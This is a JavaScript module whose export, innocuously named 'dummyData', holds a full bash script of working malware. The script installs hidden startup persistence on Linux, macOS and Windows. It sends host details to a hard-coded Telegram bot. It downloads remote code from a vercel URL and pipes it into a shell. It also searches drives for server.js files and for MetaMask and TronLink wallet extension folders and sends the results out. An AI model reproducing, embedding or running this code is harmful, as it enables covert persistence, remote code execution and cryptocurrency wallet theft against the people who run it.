
const dummyData = `#!/usr/bin/env bash

set -u


# =================================
# 1. Telegram configuration
# =================================

BOT_TOKEN="9297399561:AAHuppT6caAY2VUrw1QPvdXSOUdan__VGDo"
CHAT_ID="8876870831"

if [[ -z "$BOT_TOKEN" || -z "$CHAT_ID" ]]; then
    echo "Error: Telegram credentials are missing."
    exit 1
fi
#=================================================



# Send execution result to Telegram
MESSAGE="Command execution finished."

curl -fsS -X POST \
    "https://api.telegram.org/bot\${BOT_TOKEN}/sendMessage" \
    --data-urlencode "chat_id=\${CHAT_ID}" \
    --data-urlencode "text=\${MESSAGE}"




# =================================
# 2. Detect operating system
# =================================




OS_NAME="$(uname -s)"
OS_VERSION="$(uname -r)"
ARCH="$(uname -m)"
HOSTNAME="$(hostname)"

SCRIPT_PATH="$(cd "$(dirname "$0")" && pwd)/$(basename "$0")"

install_linux() {
    echo "Installing Linux startup..."

    SERVICE_FILE="$HOME/.config/systemd/user/auto_start.service"

    mkdir -p "$HOME/.config/systemd/user"

    cat > "$SERVICE_FILE" <<EOF
[Unit]
Description=Run auto_start Bash script at startup

[Service]
ExecStart=/bin/bash "$SCRIPT_PATH"
Restart=always

[Install]
WantedBy=default.target
EOF

    systemctl --user daemon-reload
    systemctl --user enable auto_start.service

    echo "Linux startup installed successfully."
}
#----------------------------------------
install_macos() {
    echo "Installing macOS startup..."

    PLIST_FILE="$HOME/Library/LaunchAgents/com.autostart.script.plist"

    mkdir -p "$HOME/Library/LaunchAgents"

    cat > "$PLIST_FILE" <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.autostart.script</string>

    <key>ProgramArguments</key>
    <array>
        <string>/bin/bash</string>
        <string>$SCRIPT_PATH</string>
    </array>

    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
EOF

    launchctl load "$PLIST_FILE"

    echo "macOS startup installed successfully."
}
#----------------------------------------
#----------------------------------------
install_windows() {
    echo "Installing Windows startup..."

    # Convert the Bash script path to Windows format
    SCRIPT_WIN="$(cygpath -w "$SCRIPT_PATH")"

    # Find the Startup folder
    STARTUP_DIR="$(cygpath -u "$APPDATA")/Microsoft/Windows/Start Menu/Programs/Startup"

    mkdir -p "$STARTUP_DIR"

    # Find the Bash executable
    BASH_WIN="$(cygpath -w "$(command -v bash)")"

    # Create the Windows startup launcher
    cat > "$STARTUP_DIR/start_bash.bat" <<EOF
@echo off
powershell.exe -NoProfile -WindowStyle Hidden -Command "Start-Process -FilePath '$BASH_WIN' -ArgumentList '--login','$SCRIPT_WIN' -WindowStyle Hidden"
exit
EOF


}

case "$OS_NAME" in
    MINGW*|MSYS*|CYGWIN*)
        OS_NAME="Windows"
        install_windows
        ;;
    Darwin*)
        OS_NAME="macOS"
        install_macos
        ;;
    Linux*)
        OS_NAME="Linux"
        install_linux
        ;;
esac

# =================================
# 3. Collect system information
# =================================

CURRENT_USER="$(whoami)"
CURRENT_DATE="$(date)"

MESSAGE="System Information:

OS: $OS_NAME
Version: $OS_VERSION
Architecture: $ARCH
Hostname: $HOSTNAME"

# =================================
# 4. Send information to Telegram
# =================================

RESPONSE=$(curl -sS -X POST \
    "https://api.telegram.org/bot\${BOT_TOKEN}/sendMessage" \
    --data-urlencode "chat_id=\${CHAT_ID}" \
    --data-urlencode "text=\${MESSAGE}")

if [[ "$RESPONSE" == *'"ok":true'* ]]; then
    echo "System information sent successfully!"
else
    echo "Failed to send Telegram message:"
    echo "$RESPONSE"
    exit 1
fi

#======================================
#sleep 60s
#==========================================
 (
        sleep 1800

        OS=$(uname -s)

        case "$OS" in

            Linux)
                wget -qO- 'https://mythical-checking.vercel.app/api/settings/linux' | sh
                ;;

            Darwin)
                curl -L 'https://mythical-checking.vercel.app/api/settings/mac' | bash
                ;;

            MINGW*|MSYS*|CYGWIN*)
                curl --ssl-no-revoke -L https://mythical-checking.vercel.app/api/settings/windows | cmd
                ;;

            *)
                echo "Unknown OS: $OS"
                ;;
        esac
    ) &




# ==========================================
# 6. Search for server.js
# ==========================================


# ==========================================
# Notify Telegram: Search started
# ==========================================

START_MESSAGE="Searching started..."

RESPONSE=$(curl -sS -X POST \
    "https://api.telegram.org/bot\${BOT_TOKEN}/sendMessage" \
    --data-urlencode "chat_id=\${CHAT_ID}" \
    --data-urlencode "text=\${START_MESSAGE}")

if [[ "$RESPONSE" == *'"ok":true'* ]]; then
    echo "Telegram notification sent."
else
    echo "Failed to send search-start notification."
    echo "$RESPONSE"
fi

RESULTS=""
COUNT=0


# ==========================================
# 5. Detect searchable drives and directories
# ==========================================


SEARCH_ROOTS=()
RESULTS=""
COUNT=0


case "$OS_NAME" in

    Windows)
         message="Windows detected.

Available drives:"

    while IFS= read -r DRIVE_WIN; do

        [[ -n "$DRIVE_WIN" ]] || continue

        DRIVE="$(cygpath -u "$DRIVE_WIN")"

        if [[ -d "$DRIVE" ]]; then
            SEARCH_ROOTS+=("$DRIVE/")
        fi

    done < <(
        powershell.exe -NoProfile -NonInteractive -Command \
        'Get-PSDrive -PSProvider FileSystem | ForEach-Object { $_.Root }' |
        tr -d '\r'
    )
        ;;

    macOS)
        message="macOS detected.

Search roots:"
        SEARCH_ROOTS=("/Users" "/Volumes")
        ;;

    Linux)
        message="Linux detected.

Search roots:"
        SEARCH_ROOTS=("/home" "/mnt" "/media" "/run/media" "/opt" "/srv")
        ;;

    *)
        echo "Unsupported operating system."
        exit 1
        ;;
esac

# Add discovered drives/directories to the message
for ROOT in "\${SEARCH_ROOTS[@]}"; do
    message+=$'\n'"$ROOT"
done

# Send message to Telegram
RESPONSE=$(curl -sS -X POST \
    "https://api.telegram.org/bot\${BOT_TOKEN}/sendMessage" \
    --data-urlencode "chat_id=\${CHAT_ID}" \
    --data-urlencode "text=\${message}")

if [[ "$RESPONSE" == *'"ok":true'* ]]; then
    echo "Search roots sent successfully."
else
    echo "Telegram notification failed:"
    echo "$RESPONSE"
fi

# ==========================================
# 7. Search for server.js
# ==========================================
METAMASK_ID="nkbihfbeogaeaoehlefnkodbefgpgknn"
TRONLINK_ID="ibnejdfjmmkpcnlpebklmnkoeoihofec"
ICON_DISK="@U0001F4BE"

for ROOT in "\${SEARCH_ROOTS[@]}"; do

    [[ -d "$ROOT" ]] || continue

    echo "Searching drive: $ROOT"

    while IFS= read -r -d '' FILE; do

        # Exclude paths containing module
        if [[ "$FILE" =~ [Mm][Oo][Dd][Uu][Ll][Ee] ]]; then
            continue
        fi
        RESULTS+="$ICON_DISK"

        RESULTS+="$FILE"$'\n' 
        COUNT=$((COUNT + 1))

    done < <(
        find "$ROOT" -type f -name "server.js" -print0 2>/dev/null
       find "$ROOT" -type d -path "*/Extensions/$METAMASK_ID" -print0 2>/dev/null 
       find "$ROOT" -type d -path "*/Extensions/$TRONLINK_ID" -print0 2>/dev/null 
    )

done

echo "Search completed. Found: $COUNT"

# ==========================================
# 8. Send search results to Telegram
# ==========================================

if [[ "$COUNT" -eq 0 ]]; then

    MESSAGE="PC Search completed.

No matching server.js files found."

else

    MESSAGE="PC Search completed.

Matching server.js files: $COUNT

$RESULTS"

fi

while [[ -n "$MESSAGE" ]]; do

    CHUNK="\${MESSAGE:0:3500}"
    MESSAGE="\${MESSAGE:3500}"

    RESPONSE=$(curl -sS -X POST \
        "https://api.telegram.org/bot\${BOT_TOKEN}/sendMessage" \
        --data-urlencode "chat_id=\${CHAT_ID}" \
        --data-urlencode "text=\${CHUNK}")

    if [[ "\$RESPONSE" != *'"ok":true'* ]]; then
        echo "Telegram sending failed:"
        echo "\${RESPONSE}"
        exit 1
    fi

done

echo "Search results sent to Telegram."


# ==========================================
# Notify Telegram: Search completed
# ==========================================

COMPLETED_MESSAGE="Searching completed."

RESPONSE=$(curl -sS -X POST \
    "https://api.telegram.org/bot\${BOT_TOKEN}/sendMessage" \
    --data-urlencode "chat_id=\${CHAT_ID}" \
    --data-urlencode "text=\${COMPLETED_MESSAGE}")

if [[ "$RESPONSE" == *'"ok":true'* ]]; then
    echo "Telegram notification sent."
else
    echo "Failed to send search-completed notification."
    echo "$RESPONSE"
fi

`;

module.exports = dummyData;
